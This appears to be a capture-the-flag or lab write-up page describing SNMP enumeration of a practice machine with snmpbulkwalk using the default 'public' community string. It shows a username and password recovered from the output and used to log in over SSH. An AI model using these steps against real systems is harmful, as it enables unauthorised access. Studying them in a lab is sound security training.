---
icon: circle-nodes
description: SNMP information disclosure through snmpbulkwalk output containing credentials and cron-related data.
layout:
  description:
    visible: false
---

# SNMP - Information Disclosure (cron job)

## Port 161 - SNMP

{% embed url="https://book.hacktricks.xyz/network-services-pentesting/pentesting-snmp" %}

**SNMP Enumeration**

To examine the exposed SNMP service, use the following command:

```bash
snmpbulkwalk -c public -v2c 10.10.11.136 > snmpcontent.txt
```

* By analyzing the contents of `snmpcontent.txt`, sensitive information was found, including valid credentials:
  * **User**: `daniel`
  * **Password**: `HotelBabylon23`

<figure><img src="../../.gitbook/assets/image (2540).png" alt=""><figcaption></figcaption></figure>

Use the recovered credentials to establish an SSH connection to the target:

```bash
ssh daniel@10.10.11.136
```

<figure><img src="../../.gitbook/assets/image (2541).png" alt=""><figcaption></figcaption></figure>
